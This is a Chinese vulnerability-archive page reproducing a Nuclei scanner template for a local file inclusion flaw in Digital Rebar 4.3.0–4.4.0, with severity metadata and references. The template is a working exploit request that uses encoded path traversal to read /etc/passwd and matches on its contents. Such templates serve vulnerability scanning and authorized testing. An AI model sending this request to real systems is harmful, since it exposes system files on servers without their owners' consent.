---
title: 'digitalrebar-traversal: Digital Rebar - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Digital Rebar
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/digitalrebar-traversal.yaml
biupoc_url: https://poc.biu.life/ti/ZU3lLM42pzWTJY9N3E6EaHctfZ_k2PNuu1OlD5IUuwbXo0-4kbwAj_ApnL1ZLAMM8QIDE5R7jpAw7sq3iBDrzCleVHkNfw-eTv-yfw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/digitalrebar-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=fe6b333b96d3430f9f3a37077f0e9d6b176d1d6f+69
- https://www.scribd.com/document/750003702/nykaa
---

# digitalrebar-traversal: Digital Rebar - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZU3lLM42pzWTJY9N3E6EaHctfZ_k2PNuu1OlD5IUuwbXo0-4kbwAj_ApnL1ZLAMM8QIDE5R7jpAw7sq3iBDrzCleVHkNfw-eTv-yfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Digital Rebar
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Digital Rebar versions 4.3.0, 4.3.2, 4.3.3, 4.4.0, and maybe others are vulnerable to local file inclusion because web requests can navigate outside of DRP controlled areas.

## PoC

```yaml
id: digitalrebar-traversal

info:
  name: Digital Rebar - Local File Inclusion
  author: c-sh0
  severity: high
  description: Digital Rebar versions 4.3.0, 4.3.2, 4.3.3, 4.4.0, and maybe others are vulnerable to local file inclusion because web requests can navigate outside of DRP controlled areas.
  reference:
    - https://docs.rackn.io/en/latest/doc/security/cve_20200924A.html
    - https://docs.rackn.io/en/latest/doc/release.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,rackn,digitalrebar,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0"

      - type: word
        part: header
        words:
          - 'X-Drp-Sha256sum:'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203314d1d95685fb07cabd11497fcef13030391d190229050095a3be24594797c7022100cd63e2fad3f3d49a1b08b7df2d9ad284b745a603b93f8e104bb2eb4aff70e440:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_digitalrebar-traversal-digital-rebar-local-file-inclusion.yaml`](../../pocs/2025/2025_digitalrebar-traversal-digital-rebar-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/digitalrebar-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=fe6b333b96d3430f9f3a37077f0e9d6b176d1d6f+69
- https://www.scribd.com/document/750003702/nykaa
